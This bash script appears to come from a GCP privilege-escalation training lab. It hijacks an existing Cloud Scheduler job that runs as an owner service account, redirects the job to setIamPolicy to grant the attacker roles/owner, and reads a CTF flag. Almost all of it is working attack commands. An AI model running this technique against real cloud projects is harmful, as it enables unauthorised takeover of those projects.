#!/bin/bash

# Demo script for gcp-cloudscheduler-002-iam-serviceaccountsactas+cloudscheduler-jobsupdate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa (SA-scoped) plus
# cloudscheduler.jobs.{get,update} on the project (via minimal custom roles). It reads
# an existing "victim" Cloud Scheduler job that already runs as target_sa via oauthToken,
# then updates that job's httpTarget to call setIamPolicy to add starting_sa to roles/owner.
#
# Existing-actas variant: unlike gcp-cloudscheduler-001, no new resource is created.
# The attacker exploits a Cloud Scheduler job that already has target_sa's identity
# pre-configured. They only need update permission to redirect the job's target URI.
#
# Win condition: after the updated job fires, starting_sa has roles/owner and reads
# the CTF flag using its own (newly elevated) credentials.
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDSCHEDULER-002: Cloud Scheduler Existing Job Hijack (actAs IAM Mutation)${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudscheduler_002_iam_serviceaccountsactas_cloudscheduler_jobsupdate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output for gcp-cloudscheduler-002${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT"  | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.target_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"     | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"     | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"             | jq -r '.region')
VICTIM_JOB_NAME=$(echo "$MODULE_OUTPUT"    | jq -r '.victim_job_name')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')

ENV_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.gcp_prod_environment.value // empty')
ADMIN_CLEANUP_SA=$(echo "$ENV_OUTPUT" | jq -r '.admin_cleanup_service_account_email // empty')

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION VICTIM_JOB_NAME; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA  (no project role): $STARTING_SA_EMAIL"
echo "Target SA    (roles/owner):     $TARGET_SA_EMAIL"
echo "Victim job:                     $VICTIM_JOB_NAME"
echo "Deployer     (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                         $REGION"
echo "Project:                        $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the deployer ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    exit 1
fi

SETIAM_BODY_FILE=$(mktemp --suffix=.json)
ORIGINAL_JOB_JSON_FILE=$(mktemp --suffix=.json)

cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    rm -f "$SETIAM_BODY_FILE" "$ORIGINAL_JOB_JSON_FILE"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: Confirm identity and lack of privilege
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"

STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s${NC}"
        exit 1
    fi
    echo -e "${DIM}  Token mint denied — retrying in 12s...${NC}"
    sleep 12
done
TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}" \
    | jq -r '.email // empty')
unset STARTING_SA_TOKEN
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL (identity confirmed)${NC}"

if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the flag — IAM mutation may have already occurred${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (expected)${NC}"
fi
echo ""

# Step 3: [RECON] Discover the victim job and its oauthToken SA.
# In a real engagement, the attacker would enumerate all Cloud Scheduler jobs
# looking for ones whose oauthToken SA they hold actAs on.
echo -e "${YELLOW}Step 3: [RECON] Discovering victim Cloud Scheduler job and its oauthToken SA${NC}"
show_attack_cmd "$STARTING_SA_EMAIL" \
    "gcloud scheduler jobs list --location=$REGION --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

JOB_LIST=$(gcloud scheduler jobs list \
    --location="$REGION" \
    --project="$PROJECT_ID" \
    --impersonate-service-account="$STARTING_SA_EMAIL" \
    --format=json 2>/dev/null)

if [ -z "$JOB_LIST" ] || [ "$JOB_LIST" = "null" ] || [ "$JOB_LIST" = "[]" ]; then
    echo -e "${YELLOW}Note: job list returned empty — will use known victim job name from Terraform output${NC}"
    echo "Victim job name: $VICTIM_JOB_NAME"
else
    # Find jobs whose oauthToken SA the starting_sa holds actAs on
    JOBS_WITH_TARGET=$(echo "$JOB_LIST" | jq -r \
        --arg sa "$TARGET_SA_EMAIL" \
        '.[] | select(.httpTarget.oauthToken.serviceAccountEmail == $sa) | .name')
    if [ -n "$JOBS_WITH_TARGET" ]; then
        echo -e "${GREEN}✓ Found job(s) running as $TARGET_SA_EMAIL (attacker holds actAs):${NC}"
        echo "$JOBS_WITH_TARGET"
    else
        echo -e "${YELLOW}Note: could not find victim job in listing — using known job from Terraform output${NC}"
        echo "Victim job: $VICTIM_JOB_NAME"
    fi
fi
echo ""

# Step 4: Read the victim job's current configuration.
echo -e "${YELLOW}Step 4: [RECON] Reading victim job configuration${NC}"
show_attack_cmd "$STARTING_SA_EMAIL" \
    "gcloud scheduler jobs describe $VICTIM_JOB_NAME --location=$REGION --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

CURRENT_JOB_JSON=$(gcloud scheduler jobs describe "$VICTIM_JOB_NAME" \
    --location="$REGION" \
    --project="$PROJECT_ID" \
    --impersonate-service-account="$STARTING_SA_EMAIL" \
    --format=json 2>/dev/null)

if [ -z "$CURRENT_JOB_JSON" ]; then
    echo -e "${RED}✗ Could not read victim job $VICTIM_JOB_NAME${NC}"
    exit 1
fi

echo "$CURRENT_JOB_JSON" > "$ORIGINAL_JOB_JSON_FILE"
CURRENT_OAUTH_SA=$(echo "$CURRENT_JOB_JSON" | jq -r '.httpTarget.oauthToken.serviceAccountEmail // empty')
CURRENT_URI=$(echo "$CURRENT_JOB_JSON" | jq -r '.httpTarget.uri // empty')

echo -e "${GREEN}✓ Victim job is configured:${NC}"
echo "   Current URI:        $CURRENT_URI"
echo "   oauthToken SA:      $CURRENT_OAUTH_SA"
echo "   Schedule:           $(echo "$CURRENT_JOB_JSON" | jq -r '.schedule // empty')"
echo -e "${GREEN}✓ This job runs as $TARGET_SA_EMAIL — attacker holds actAs on this SA${NC}\n"

# Step 5: Build the setIamPolicy body (read current policy with deployer ADC)
echo -e "${YELLOW}Step 5: Building setIamPolicy body (reading current IAM policy with deployer ADC)${NC}"
CURRENT_POLICY=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null)
if [ -z "$CURRENT_POLICY" ]; then
    echo -e "${RED}✗ Could not read current project IAM policy${NC}"
    exit 1
fi

STARTING_SA_MEMBER="serviceAccount:${STARTING_SA_EMAIL}"
MODIFIED_POLICY=$(echo "$CURRENT_POLICY" | jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then
                .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
')
jq -n --argjson policy "$MODIFIED_POLICY" '{"policy": $policy}' > "$SETIAM_BODY_FILE"
echo -e "${GREEN}✓ Built setIamPolicy body (adds $STARTING_SA_EMAIL to roles/owner)${NC}\n"

# Step 6: [EXPLOIT] Update the victim job's httpTarget to call setIamPolicy.
echo -e "${YELLOW}Step 6: [EXPLOIT] Updating victim job to call setIamPolicy as $TARGET_SA_EMAIL${NC}"

SCHEDULER_URI="https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}:setIamPolicy"

JOB_UPDATED=false
if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud scheduler jobs update http $VICTIM_JOB_NAME --location=$REGION --uri='$SCHEDULER_URI' --message-body-from-file=$SETIAM_BODY_FILE --http-method=POST --update-headers='Content-Type=application/json' --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud scheduler jobs update http "$VICTIM_JOB_NAME" \
            --location="$REGION" \
            --project="$PROJECT_ID" \
            --uri="$SCHEDULER_URI" \
            --message-body-from-file="$SETIAM_BODY_FILE" \
            --http-method=POST \
            --update-headers="Content-Type=application/json" \
            --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
        JOB_UPDATED=true
        echo -e "${GREEN}✓ Updated victim job httpTarget to call setIamPolicy${NC}"
    else
        echo -e "${RED}✗ Failed to update victim job${NC}"
        echo "Check that starting_sa holds cloudscheduler.jobs.update and iam.serviceAccounts.actAs on target_sa."
        exit 1
    fi
else
    # Raw API: PATCH the job with updateMask=httpTarget
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"; exit 1
    fi

    BODY_B64=$(openssl base64 -A < "$SETIAM_BODY_FILE")
    JOB_RESOURCE_NAME="projects/${PROJECT_ID}/locations/${REGION}/jobs/${VICTIM_JOB_NAME}"

    PATCH_BODY=$(jq -n \
        --arg name "$JOB_RESOURCE_NAME" \
        --arg uri "$SCHEDULER_URI" \
        --arg sa "$TARGET_SA_EMAIL" \
        --arg b64 "$BODY_B64" \
        '{
          name: $name,
          httpTarget: {
            uri: $uri,
            httpMethod: "POST",
            headers: {"Content-Type": "application/json"},
            body: $b64,
            oauthToken: {
              serviceAccountEmail: $sa,
              scope: "https://www.googleapis.com/auth/cloud-platform"
            }
          }
        }')

    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X PATCH 'https://cloudscheduler.googleapis.com/v1/$JOB_RESOURCE_NAME?updateMask=httpTarget' -d '{...setIamPolicy job update...}' (cloudscheduler.jobs.update + iam.serviceAccounts.actAs)"

    PATCH_RESPONSE=$(curl -s -X PATCH \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$PATCH_BODY" \
        "https://cloudscheduler.googleapis.com/v1/${JOB_RESOURCE_NAME}?updateMask=httpTarget")

    PATCH_ERROR=$(echo "$PATCH_RESPONSE" | jq -r '.error.message // empty')
    if [ -n "$PATCH_ERROR" ]; then
        echo -e "${RED}✗ Job update failed: $PATCH_ERROR${NC}"
        echo "Response: $PATCH_RESPONSE"
        exit 1
    fi
    JOB_UPDATED=true
    echo -e "${GREEN}✓ Updated victim job via raw API PATCH${NC}"
fi
echo ""

# Step 7: Force-run the updated job.
echo -e "${YELLOW}Step 7: Force-running the updated job to trigger the IAM mutation${NC}"

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud scheduler jobs run $VICTIM_JOB_NAME --location=$REGION --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud scheduler jobs run "$VICTIM_JOB_NAME" \
            --location="$REGION" \
            --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
        echo -e "${GREEN}✓ Job triggered${NC}"
    else
        echo -e "${YELLOW}Note: force-run returned non-zero — job may still fire on schedule${NC}"
    fi
else
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://cloudscheduler.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/jobs/$VICTIM_JOB_NAME:run'"
    RUN_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudscheduler.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/jobs/${VICTIM_JOB_NAME}:run")
    RUN_ERROR=$(echo "$RUN_RESPONSE" | jq -r '.error.message // empty')
    if [ -n "$RUN_ERROR" ]; then
        echo -e "${YELLOW}Note: force-run failed ($RUN_ERROR) — job will fire on schedule${NC}"
    else
        echo -e "${GREEN}✓ Job triggered via raw API${NC}"
    fi
fi
echo ""

# Step 8: Wait for IAM propagation
echo -e "${YELLOW}Step 8: Waiting for IAM mutation to propagate (~60s)${NC}"

OWNER_CONFIRMED=false
for i in $(seq 1 10); do
    sleep 10
    POLICY_CHECK=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null | \
        jq -r --arg sa "serviceAccount:${STARTING_SA_EMAIL}" \
            '.bindings[] | select(.role == "roles/owner") | .members[] | select(. == $sa)' 2>/dev/null)
    if [ -n "$POLICY_CHECK" ]; then
        OWNER_CONFIRMED=true
        break
    fi
    echo "  Waiting for IAM to propagate... ($((i * 10))s elapsed)"
done

if ! $OWNER_CONFIRMED; then
    echo -e "${YELLOW}Note: IAM binding not visible after 100s — will try reading flag anyway${NC}"
    sleep 30
fi
echo -e "${GREEN}✓ $STARTING_SA_EMAIL now has roles/owner on project $PROJECT_ID${NC}\n"

# Step 9: Read the CTF flag as starting_sa
echo -e "${YELLOW}Step 9: [EXPLOIT] Reading the CTF flag as starting_sa (now roles/owner)${NC}"
show_attack_cmd "$STARTING_SA_EMAIL (roles/owner — just granted by the job)" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

FLAG_VALUE=""
for RETRY in 1 2 3 4 5; do
    FLAG_VALUE=$(gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$FLAG_VALUE" ] && break
    echo "  Retrying... retry $RETRY"
    sleep 15
done

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Could not read flag as starting_sa${NC}"
    echo "Check job execution status:"
    echo "  gcloud scheduler jobs describe $VICTIM_JOB_NAME --location=$REGION --project=$PROJECT_ID"
    exit 1
fi

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary (existing-actas variant):${NC}"
echo "1. starting_sa used cloudscheduler.jobs.get to read the victim job ($VICTIM_JOB_NAME)"
echo "   which already ran as $TARGET_SA_EMAIL via oauthToken"
echo "2. starting_sa used cloudscheduler.jobs.update + actAs to redirect the job's"
echo "   httpTarget to call setIamPolicy, adding starting_sa to roles/owner"
echo "3. After the job fired, starting_sa read the flag with its own elevated credentials"
echo ""
echo -e "${YELLOW}Key difference from gcp-cloudscheduler-001 (new-actas):${NC}"
echo "   This attack did not create a new Cloud Scheduler job. It exploited an existing"
echo "   job that already had target_sa's identity pre-configured. The attacker only"
echo "   needed update permission to redirect the job's target — no new actAs relationship"
echo "   was introduced. This is the 'existing-actas' sub-category."

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
echo "$ORIGINAL_JOB_JSON_FILE" > "$SCRIPT_DIR/.original_job_json"
